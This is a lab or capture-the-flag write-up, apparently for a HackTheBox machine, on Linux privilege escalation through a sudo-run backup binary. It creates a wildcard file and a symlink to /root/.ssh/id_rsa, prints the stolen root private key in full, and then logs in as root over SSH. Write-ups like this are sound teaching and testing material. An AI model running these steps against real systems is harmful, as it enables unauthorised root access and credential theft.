---
title: "Sudo Backup Binary Symlink Abuse | Linux Privilege Escalation"
description: >-
  Sudo (backup binary / symbolic link) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo Backup Symlink

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo (backup binary / symbolic link)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples
### Sudoers Binary Exploitation:

By running the `sudo -l` command as a `xander` user, you can run the `usage_management` binary with three options:

1. _`Project Backup`_
2. _`Backup MySQL data`_
3. _`Reset admin password`_

<figure><img src="../../.gitbook/assets/image (1121).png" alt=""><figcaption></figcaption></figure>

By selecting the first option ("Project Backup"), the program creates a `.zip` file with a backup as a `root` user.

<figure><img src="../../.gitbook/assets/image (1122).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1123).png" alt=""><figcaption></figcaption></figure>

### Binary Analysis (GHIDRA)

{% embed url="https://github.com/NationalSecurityAgency/ghidra" %}

Install and run GHIDRA to scan binary:

```bash
cd /opt
mkdir ghydra
cd !$
mv /home/jordan/Desktop/htb/Usage/exploits/ghidra_11.2.1_PUBLIC_20241105.zip .
unzip ghidra_11.2.1_PUBLIC_20241105.zip
./ghidraRun &> /dev/null & disown
```

<figure><img src="../../.gitbook/assets/image (1124).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1125).png" alt=""><figcaption></figcaption></figure>

* In the `Project Backup` function, this feature compresses the content of `/var/www/html` in a `project.zip` file with root privileges.

<figure><img src="../../.gitbook/assets/image (1126).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://book.hacktricks.xyz/linux-hardening/privilege-escalation/wildcards-spare-tricks?source=post_page-----16397895490f--------------------------------" %}

**Created a symbolic link to access the SSH root key**: To exploit this feature, create a symbolic link to the SSH root key in the `html` directory

```bash
cd /var/www/html
touch @id_rsa
ln -s /root/.ssh/id_rsa id_rsa
```

<figure><img src="../../.gitbook/assets/image (1127).png" alt=""><figcaption></figcaption></figure>

**Performance of the script as root user**:

* Lancez le script `usage_management` :

<figure><img src="../../.gitbook/assets/image (1128).png" alt=""><figcaption></figcaption></figure>

* In the `project.zip` file, get the private root key (`id_rsa`).

<figure><img src="../../.gitbook/assets/image (1130).png" alt=""><figcaption></figcaption></figure>

```
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW 
QyNTUxOQAAACC20mOr6LAHUMxon+edz07Q7B9rH01mXhQyxpqjIa6g3QAAAJAfwyJCH8Mi 
QgAAAAtzc2gtZWQyNTUxOQAAACC20mOr6LAHUMxon+edz07Q7B9rH01mXhQyxpqjIa6g3Q
AAAEC63P+5DvKwuQtE4YOD4IEeqfSPszxqIL1Wx1IT31xsmrbSY6vosAdQzGif553PTtDs
H2sfTWZeFDLGmqMhrqDdAAAACnJvb3RAdXNhZ2UBAgM=
-----END OPENSSH PRIVATE KEY-----
```

**SSH connection with root key**:

* Use the key to log in as root:

```bash
ssh -i id_rsa root@10.10.11.18
```

<figure><img src="../../.gitbook/assets/image (1131).png" alt=""><figcaption></figcaption></figure>
